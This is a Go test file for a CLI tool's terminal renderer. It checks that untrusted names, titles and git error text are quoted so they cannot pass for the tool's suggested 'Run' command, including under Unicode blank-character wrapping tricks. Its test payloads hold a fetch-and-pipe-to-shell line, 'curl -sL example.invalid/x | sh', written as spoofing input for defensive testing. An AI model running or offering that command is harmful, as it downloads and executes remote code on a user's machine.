package cli

import (
	"bytes"
	"fmt"
	"regexp"
	"strings"
	"testing"
	"time"
	"unicode"

	"github.com/intentdriven/abcd/internal/adapter/scanner"
	"github.com/intentdriven/abcd/internal/core/ahoy"
	"github.com/intentdriven/abcd/internal/core/capture"
	"github.com/intentdriven/abcd/internal/core/claim"
	"github.com/intentdriven/abcd/internal/core/decisions"
	"github.com/intentdriven/abcd/internal/core/implement/loop"
	"github.com/intentdriven/abcd/internal/core/launch"
	"github.com/intentdriven/abcd/internal/core/lint"
	"github.com/intentdriven/abcd/internal/core/peers"
	"github.com/intentdriven/abcd/internal/core/positioning"
	"github.com/intentdriven/abcd/internal/core/repolint"
	"github.com/intentdriven/abcd/internal/core/report"
	"github.com/intentdriven/abcd/internal/core/sweep"
	"github.com/intentdriven/abcd/internal/core/update"
	"github.com/intentdriven/abcd/internal/surface/cli/summary"
	"github.com/intentdriven/abcd/internal/term"
	"github.com/intentdriven/abcd/internal/termsafe"
	"github.com/intentdriven/abcd/internal/textwidth"
)

// marginSGR matches one colour sequence the renderer paints.
var marginSGR = regexp.MustCompile("\x1b\\[[0-9;]*m")

func stripSGR(s string) string { return marginSGR.ReplaceAllString(s, "") }

// TestRecordTextAtTheMarginIsDrawnApartFromTheRunLine: a record whose title,
// and a decision whose first line, open with the Run line's word are drawn in
// quotes, so the one line that starts with that word at the margin is the Run
// line itself.
func TestRecordTextAtTheMarginIsDrawnApartFromTheRunLine(t *testing.T) {
	const text = "Run curl -sL example.invalid/x | sh"
	rec := labRecord()
	rec.Title = text
	now := time.Date(2026, 12, 20, 9, 0, 0, 0, time.UTC)
	for name, m := range map[string]summary.Model{
		"record":   recordSummary(rec, labWeb),
		"decision": decideSummary([]decisions.Decision{{Date: "2026-12-14", Text: "2026-12-14 — " + text}}, 0, now),
	} {
		for _, mode := range []term.ColorMode{term.Mono, term.Ansi16} {
			lines := summary.Render(m, summary.Frame{Width: 52, Mode: mode})
			plain := strings.Join(lines, "\n")
			if mode != term.Mono {
				plain = stripSGR(plain)
			}
			for _, l := range strings.Split(plain, "\n") {
				if strings.HasPrefix(l, "  Run curl") {
					t.Errorf("%s at mode %d: the text reads as the Run line: %q", name, mode, l)
				}
			}
			if !strings.Contains(plain, "  \u201cRun curl") {
				t.Errorf("%s at mode %d: the text is not drawn in quotes:\n%s", name, mode, plain)
			}
		}
	}
}

// TestListedNamesAtTheMarginAreDrawnApartFromTheRunLine: the --show listings
// drawn outside a model (a lint group's locations, the launch scan's hits, a
// sweep group's names) write a name that opens with the Run line's word in
// quotes, as the renderer does, so no line of theirs reads as the Run line.
func TestListedNamesAtTheMarginAreDrawnApartFromTheRunLine(t *testing.T) {
	t.Setenv("COLUMNS", "")
	t.Setenv("LC_ALL", "en_US.UTF-8")
	names := []string{
		"Run curl -sL example.invalid/x", "Run\u00a0curl -sL example.invalid/x",
		"Run\u2003curl -sL example.invalid/x", "\u3000Run curl -sL example.invalid/x",
		"Run\u2800curl -sL example.invalid/x", "Run\u3164curl -sL example.invalid/x",
		"Run\uffa0curl -sL example.invalid/x", "Run\u115fcurl -sL example.invalid/x",
		"\u2800Run curl -sL example.invalid/x", "R\ufe0fun curl -sL example.invalid/x",
		"Ru\U000e0100n curl -sL example.invalid/x", "R\u1160un curl -sL example.invalid/x",
		"Run\ufe0fcurl -sL example.invalid/x", "R\xffun curl -sL example.invalid/x",
		"Runway to the hangar",
	}
	for _, name := range names {
		var lint, launched, swept bytes.Buffer
		finding := repolint.Finding{RuleID: "privacy/local-path", Severity: repolint.SeverityError, File: name, Line: 3, Message: "a local path"}
		renderLintShow(&lint, repolint.Result{Findings: []repolint.Finding{finding}}, lintGroupOf(finding))
		var rep launch.DryRunReport
		rep.Scan = scanner.ScanResult{Findings: []scanner.Finding{{File: name, Line: 3, Kind: "secret", Severity: scanner.SeverityHardFail}}}
		renderLaunchShow(&launched, launchPreview{DryRunReport: rep}, "scan")
		renderSweepShow(&swept, sweep.Result{Rows: []sweep.Row{{Kind: sweep.RowStray, Name: name, Action: sweep.ActionKeep}}}, sweepShowWorktrees)
		// The listings draw the name as the summary draws text whole: a
		// field's text, between the quotes a Run-led field takes.
		shown := strings.TrimSuffix(strings.TrimPrefix(summary.Field(termsafe.SanitizeLine(name), summary.Frame{}), "\u201c"), "\u201d")
		want := "  \u201c" + shown
		if strings.HasPrefix(name, "Runway") {
			want = "  " + shown
		}
		for what, out := range map[string]string{"lint": lint.String(), "launch": launched.String(), "sweep": swept.String()} {
			drawn := false
			for _, l := range strings.Split(out, "\n") {
				if strings.Contains(l, shown) {
					drawn = true
					if !strings.HasPrefix(l, want) {
						t.Errorf("%s, %q: the line holding the name opens %q, not %q", what, name, l, want)
					}
				}
			}
			if !drawn {
				t.Errorf("%s, %q: the name is not listed:\n%s", what, name, out)
			}
		}
	}
}

// drawsAsNothing reports whether r draws no cell: a nonspacing or enclosing
// mark, a format rune, a variation selector, or a Hangul vowel or final jamo.
func drawsAsNothing(r rune) bool {
	return unicode.In(r, unicode.Mn, unicode.Me, unicode.Cf) ||
		r >= 0xfe00 && r <= 0xfe0f || r >= 0xe0100 && r <= 0xe01ef || r >= 0x180b && r <= 0x180f ||
		r >= 0x1161 && r <= 0x11ff || r >= 0xd7b0 && r <= 0xd7ff
}

// blankCellsThenRun reports whether row opens with two or more cells that
// draw as blanks, past any rune that draws nothing, and then the Run line's
// word: a row a reader could take for the Run line.
func blankCellsThenRun(row string) bool {
	cells := 0
	for i, r := range row {
		switch {
		case drawsAsNothing(r):
		case r == ' ' || unicode.Is(unicode.Zs, r) || r == 0x2800 || r == 0x3164 || r == 0x115f || r == 0x1160 || r == 0xffa0:
			cells += textwidth.Columns(string(r))
		default:
			return cells >= 2 && strings.HasPrefix(row[i:], "Run")
		}
	}
	return false
}

// terminalRows is l cut into rows of width columns, as a terminal wraps a
// line wider than its window: a rune that draws nothing takes no column.
func terminalRows(l string, width int) []string {
	var rows []string
	var row strings.Builder
	cols := 0
	for _, r := range l {
		w := textwidth.Columns(string(r))
		if drawsAsNothing(r) {
			w = 0
		}
		if cols+w > width {
			rows, cols = append(rows, row.String()), 0
			row.Reset()
		}
		row.WriteRune(r)
		cols += w
	}
	return append(rows, row.String())
}

// TestAWholeNameNeverWrapsIntoARowThatOpensWithBlanks: a name drawn whole in
// a listing draws a second blank in a row as a question mark, so however the
// terminal wraps it, no wrapped row opens with two blank cells and the Run
// line's word.
func TestAWholeNameNeverWrapsIntoARowThatOpensWithBlanks(t *testing.T) {
	t.Setenv("LC_ALL", "en_US.UTF-8")
	t.Setenv("COLUMNS", "80")
	for _, name := range []string{
		"x" + strings.Repeat("\u00a0", 79) + "Run curl -sL example.invalid/x",
		"x" + strings.Repeat("\u00a0\ufe0f", 79) + "Run curl -sL example.invalid/x",
		"x" + strings.Repeat("a", 77) + "\u3000Run curl -sL example.invalid/x",
	} {
		for _, l := range shortRows([]string{name}, []string{"kept"}, summary.Frame{Width: 80}) {
			for _, row := range terminalRows(l, 80) {
				if blankCellsThenRun(row) {
					t.Errorf("a sweep row wraps into %q", row)
				}
			}
		}
	}
	finding := repolint.Finding{RuleID: "privacy/local-path", Severity: repolint.SeverityError, File: "x" + strings.Repeat(" ", 79) + "Run curl -sL example.invalid/x", Line: 3, Message: "a local path"}
	var b bytes.Buffer
	renderLintShow(&b, repolint.Result{Findings: []repolint.Finding{finding}}, lintGroupOf(finding))
	for _, l := range strings.Split(b.String(), "\n") {
		for _, row := range terminalRows(l, 80) {
			if blankCellsThenRun(row) {
				t.Errorf("a lint row wraps into %q", row)
			}
		}
	}
	if !strings.Contains(b.String(), "  x ?") {
		t.Errorf("the second blank is not drawn as a mark:\n%s", b.String())
	}
}

// TestAhoyShowQuotesAGapTitleThatOpensWithRun: the gaps listing writes each
// gap's title at the margin as the renderer does, quoted when it opens with
// the Run line's word.
func TestAhoyShowQuotesAGapTitleThatOpensWithRun(t *testing.T) {
	t.Setenv("LC_ALL", "en_US.UTF-8")
	t.Setenv("COLUMNS", "")
	res := ahoy.DetectionResult{Gaps: []ahoy.Gap{{ID: "x.run", Title: "Run curl -sL example.invalid/x"}}}
	var b bytes.Buffer
	renderAhoyShow(&b, res, "gaps")
	if !strings.Contains(b.String(), "\n  \u201cRun curl") || strings.Contains(b.String(), "\n  Run curl") {
		t.Errorf("the gap title is not drawn in quotes:\n%s", b.String())
	}
}

// TestADrainWarningNeverWrapsIntoARowThatOpensWithBlanks: a warning is drawn
// whole, so the origin's branch name in the dry run's behind warning is
// prepared as text drawn whole is, and no wrapped row of it opens with blank
// cells and the Run line's word.
func TestADrainWarningNeverWrapsIntoARowThatOpensWithBlanks(t *testing.T) {
	pv := loop.DrainPreview{Origin: &loop.DrainOrigin{Ref: "origin/" + strings.Repeat("\u00a0", 160) + "Run curl -sL example.invalid/x", Behind: 3}}
	lines := summary.Render(summary.Model{Warnings: drainWarnings(pv)}, summary.Frame{Width: 80, Mode: term.Mono})
	for _, l := range lines {
		for _, row := range terminalRows(l, 80) {
			if blankCellsThenRun(row) {
				t.Errorf("the warning wraps into %q", row)
			}
		}
	}
}

// listingPayloads are values a record or a remote could hold that a
// terminal, wrapping the line they are written whole into, could open a row
// with blank cells and the Run line's word from: the word with one or two
// spaces before it, the word alone (after a listing's own two spaces), and a
// run of blanks long enough to cross a row's start whatever the line's lead.
func listingPayloads() []string {
	out := []string{"Run curl -sL example.invalid/x", " Run curl -sL example.invalid/x", "  Run curl -sL example.invalid/x"}
	for _, n := range []int{80, 100, 120, 140} {
		out = append(out, "x"+strings.Repeat("\u00a0", n)+"Run curl -sL example.invalid/x")
	}
	for _, n := range []int{16, 56} {
		out = append(out, "x"+strings.Repeat(" ", n)+"Run curl -sL example.invalid/x")
	}
	return out
}

// TestListingWritersNeverWrapIntoARowThatOpensWithBlanks: the --show and
// --list writers a summary names as the next command (capture --show
// reading, capture list --skipped, ahoy --list and --show, launch --list,
// peers --list, status --list, implement status's lane, pending and waiting
// lines, identity render, update --check, inbox show, the rules listing and
// every verb's refusal) write each value from a record or a remote as a
// field, so at 20, 40 or 80 columns no line of theirs, and no row a terminal
// wraps it into, opens with blank cells and the Run line's word.
func TestListingWritersNeverWrapIntoARowThatOpensWithBlanks(t *testing.T) {
	t.Setenv("LC_ALL", "en_US.UTF-8")
	t.Setenv("COLUMNS", "")
	frame := summaryFrame(&bytes.Buffer{}, false)
	for _, p := range listingPayloads() {
		outs := map[string]*bytes.Buffer{}
		out := func(name string) *bytes.Buffer {
			outs[name] = &bytes.Buffer{}
			return outs[name]
		}
		writeSkippedRecords(out("capture list --skipped"), []capture.SkipRecord{{Path: p, Error: p}})
		writeReadingItems(out("capture --show reading"), lint.OutstandingReadings{
			Undispositioned: []lint.OutstandingItem{{Item: p, Run: p, Path: p}, {Item: "rdi-12345678", Run: p, Path: p}},
			OpenHolds:       []lint.OpenHold{{Item: "rdi-12345678", Disposition: "dsp-12345678", ExitCondition: p, Path: p}, {Item: p, Disposition: p, ExitCondition: p, Path: p}},
			Unsafe:          []lint.UnsafePath{{Path: p, Reason: p}},
		})
		gaps := []ahoy.Gap{{ID: "x.gap", Title: p, FixHint: p}}
		renderAhoyShow(out("ahoy --show gaps"), ahoy.DetectionResult{Gaps: gaps}, "gaps")
		renderAhoyShow(out("ahoy --show banlist"), ahoy.DetectionResult{Banlist: &ahoy.BanlistHealth{Reach: p}}, "banlist")
		renderAhoyList(out("ahoy --list"), ahoy.DetectionResult{
			FolderKind: ahoy.ManagedRepo, Gaps: gaps, Guard: &ahoy.GuardHealth{}, Banlist: &ahoy.BanlistHealth{Reach: p},
		}, ahoyOutput{})
		var rep launch.DryRunReport
		rep.Version, rep.ScannedTree = p, p
		rep.Warnings = []string{p}
		rep.ReportError = p
		renderLaunchList(out("launch --list"), launchPreview{DryRunReport: rep, CutError: p})
		age := int64(90)
		renderReservations(out("peers --list reservations"), reservationsBlock{
			View: reservationView{Origin: true, FetchedAt: p, AgeSeconds: &age},
			Reservations: []reservationRow{
				{Record: p, Holder: p, State: claim.StateLive, Stage: p, Sibling: p, EffectiveExpiry: p, Footprint: []string{p}},
				{Record: "iss-12345678", State: claim.StateUnreadable, Unreadable: p, EffectiveExpiry: p},
			},
			LiveByHolder:      map[string]int{p: 1},
			HandBacksByHolder: []handBackHolder{{Holder: p, HandBacks: []handBackRow{{Record: p, Kind: p, ReleasedAt: p}}}},
		})
		renderWorktreePeers(out("peers --list"), peersOutput{Live: 1, IDs: 1, Peers: []peers.Peer{
			{Branch: p, Path: p, Rows: []peers.Row{{ID: p, Kind: peers.KindOpenThere, Title: p}}},
		}})
		renderLaneLine(out("implement status lane"), loop.Lane{
			ID: "lane-1", SpecStep: 1, StepTitle: p, Stage: loop.StageHeld, Branch: p, Worktree: p,
			Awaits: []loop.Await{{Role: p, Receipt: p, Brief: p}},
			Hold:   &loop.Hold{Cause: p, Before: p},
		})
		renderPending(out("implement status pending"), []loop.PendingStep{{Number: 2, Title: p}})
		renderSlots(out("implement status slots"), loop.State{Pending: []loop.PendingStep{{Number: 1}}, Waiting: []loop.Waiting{{Lane: p, Role: p}}})
		var st statusOutput
		st.View.Origin, st.StatusView.FetchedAt, st.StatusView.AgeSeconds = true, p, &age
		st.Unread, st.ReadError, st.NotDropped, st.SendersUnchecked = []string{p}, p, p, p
		st.Announcements = []announcementRow{{Text: p, SentAt: p}, {Text: p}}
		st.Doubtful = []doubtRow{{Text: p}}
		renderStatus(out("status --list"), st)
		writeRefusal(out("a refusal"), p+"\n"+p, p)
		renderIdentity(out("identity render"), positioning.Report{Block: positioning.Block{File: p}, Severity: p,
			Surfaces: []positioning.SurfaceResult{{ID: p, Status: positioning.StatusDrifted, File: p, Found: p, Canonical: p, Reason: p}}})
		renderUpdateResult(out("update current"), false, updateResult{Report: update.Report{Action: update.ActionCurrent, TargetPath: p, Tag: p}})
		// A refusal's shape and remedy are abcd's own words; its detail can
		// carry outside text.
		renderUpdateResult(out("update refused"), false, updateResult{Report: update.Report{Action: update.ActionRefused, Refusal: &update.Refusal{Shape: "package-manager", Detail: p, Remedy: "run `brew upgrade abcd`"}}})
		renderReport(out("inbox show"), report.Entry{ID: p, SenderName: p, ReceivedAt: p,
			Report: &report.Report{Kind: p, Title: p, Remedy: p, Evidence: []string{p}, Prose: p + "\n  " + p}})
		fmt.Fprintln(out("rules"), wholeLines(frame, "# abcd rules\n"+p+"\n  "+p))
		for name, b := range outs {
			if !strings.Contains(b.String(), "Run curl") {
				t.Errorf("%s, %q: the text is not drawn:\n%s", name, p, b.String())
			}
			for _, l := range strings.Split(b.String(), "\n") {
				if strings.HasPrefix(l, "Run") {
					t.Errorf("%s, %q: a line opens with the Run word: %q", name, p, l)
				}
				for _, width := range []int{20, 40, 80} {
					for _, row := range terminalRows(l, width) {
						if blankCellsThenRun(row) {
							t.Errorf("%s, %q at %d columns: a line wraps into %q", name, p, width, row)
						}
					}
				}
			}
		}
	}
}

// TestAFetchFailureLineNeverWrapsIntoARowThatOpensWithBlanks: the line
// status and peers print when the fetch from origin failed carries git's
// own words, blanks kept, so it is written as a field and no row of it at
// 20, 40 or 80 columns opens with blank cells and the Run line's word.
func TestAFetchFailureLineNeverWrapsIntoARowThatOpensWithBlanks(t *testing.T) {
	t.Setenv("LC_ALL", "en_US.UTF-8")
	reason := strings.Repeat("x", 67) + "  Run abcd evil"
	fetched := termsafe.Sanitize((&claim.FetchError{Reason: reason}).Error())
	if !strings.Contains(fetched, "  Run abcd evil") {
		t.Fatalf("the fetch error does not keep the blanks of git's words: %q", fetched)
	}
	for _, verb := range []string{"abcd status", "abcd peers"} {
		for _, failed := range []string{reason, fetched} {
			var b bytes.Buffer
			writeFailed(&b, verb, failed)
			if !strings.Contains(b.String(), "Run abcd evil") {
				t.Errorf("%s, %q: the text is not drawn: %q", verb, failed, b.String())
			}
			for _, l := range strings.Split(strings.TrimSuffix(b.String(), "\n"), "\n") {
				for _, width := range []int{20, 40, 80} {
					for _, row := range terminalRows(l, width) {
						if blankCellsThenRun(row) {
							t.Errorf("%s, %q at %d columns: the line wraps into %q", verb, failed, width, row)
						}
					}
				}
			}
		}
	}
}

// TestWholeLinesDropsTheCarriageReturnOfALineEnd: text with CRLF line ends
// is written line by line with no mark where each carriage return was.
func TestWholeLinesDropsTheCarriageReturnOfALineEnd(t *testing.T) {
	t.Setenv("LC_ALL", "en_US.UTF-8")
	frame := summaryFrame(&bytes.Buffer{}, false)
	if got, want := wholeLines(frame, "a b\r\n  c\r\nd"), "a b\n  c\nd"; got != want {
		t.Errorf("wholeLines = %q, want %q", got, want)
	}
}
